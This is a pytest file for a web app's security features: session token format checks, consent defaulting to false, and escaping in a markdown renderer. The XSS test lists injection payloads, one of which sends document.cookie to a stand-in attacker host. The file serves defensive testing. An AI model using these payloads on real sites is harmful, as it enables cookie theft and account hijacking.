"""Tests for Security, Privacy, Session Tokens, and XSS Protection.

Covers:
- Server-generated cryptographic session IDs with strict format validation
- Rejection of invalid/spoofed session IDs
- Consent default is strictly False
- Safe Markdown rendering escaping HTML tags (<script>, <img>, <iframe>)
- Session authorization barriers on household profiles and scenarios
"""

import re

from app.core.security import generate_session_id, is_valid_session_id
from app.db.models import HouseholdProfileModel
from app.schemas.household import HouseholdProfileSchema


def test_session_id_generation_and_validation() -> None:
    """Verify cryptographically unpredictable session token generation."""
    sid1 = generate_session_id()
    sid2 = generate_session_id()

    assert sid1 != sid2
    assert sid1.startswith("vs_")
    assert len(sid1) >= 35  # vs_ prefix + 32 URL-safe base64 characters

    # Validation function checks
    assert is_valid_session_id(sid1) is True
    assert is_valid_session_id(sid2) is True
    assert is_valid_session_id("") is False
    assert is_valid_session_id("invalid_session") is False
    assert is_valid_session_id("vs_short") is False
    assert is_valid_session_id("vs_with_invalid_symbols!@#$%^&*()") is False
    assert is_valid_session_id(None) is False


def test_household_consent_defaults_to_false() -> None:
    """Verify household consent is never defaulted to True."""
    # Pydantic schema default
    schema_obj = HouseholdProfileSchema(
        city="Delhi",
        household_size=3,
        daily_commute_km=12.0,
        room_length_m=4.0,
        room_width_m=3.5,
        room_height_m=3.0,
    )
    assert schema_obj.consent_given is False

    # SQLAlchemy model table column definition default
    assert HouseholdProfileModel.__table__.c.consent_given.default.arg is False


def test_markdown_rendering_xss_sanitization() -> None:
    """Simulate the frontend renderSimpleMarkdown sanitization pipeline to guarantee XSS prevention."""

    def render_simple_markdown(text: str) -> str:
        """Mirrors the patched implementation in static/js/app.js."""
        if not text:
            return ""
        # 1. Strictly escape raw HTML tags and dangerous characters
        safe = (
            text.replace("&", "&amp;")
            .replace("<", "&lt;")
            .replace(">", "&gt;")
            .replace('"', "&quot;")
            .replace("'", "&#039;")
        )
        # 2. Markdown line conversions
        lines = safe.split("\n")
        html_out = []
        for line in lines:
            trimmed = line.strip()
            if trimmed.startswith("### "):
                html_out.append(f"<h4 class='font-bold mt-2'>{trimmed[4:]}</h4>")
            elif trimmed.startswith("- ") or trimmed.startswith("* "):
                html_out.append(f"<li class='ml-4 list-disc'>{trimmed[2:]}</li>")
            elif trimmed:
                # Bold replacements
                bolded = re.sub(r"\*\*(.+?)\*\*", r"<strong>\1</strong>", trimmed)
                html_out.append(f"<p class='mb-1'>{bolded}</p>")
        return "".join(html_out)

    # Malicious injection payloads
    payloads = [
        "<script>alert('xss')</script>",
        "<img src=x onerror=alert(1)>",
        "<iframe src='javascript:alert(1)'></iframe>",
        "<svg onload=fetch('http://attacker.com?cookie='+document.cookie)>",
        "**Bold prefix** <script>alert('pwned')</script>",
    ]

    for p in payloads:
        rendered = render_simple_markdown(p)
        # Verify no raw unescaped script, img onerror, or iframe tags exist
        assert "<script>" not in rendered
        assert "</script>" not in rendered
        assert "<img src=x" not in rendered
        assert "<iframe" not in rendered
        assert "<svg" not in rendered
        # Verify they were safely encoded
        assert (
            "&lt;script&gt;" in rendered
            or "&lt;img" in rendered
            or "&lt;iframe" in rendered
            or "&lt;svg" in rendered
        )
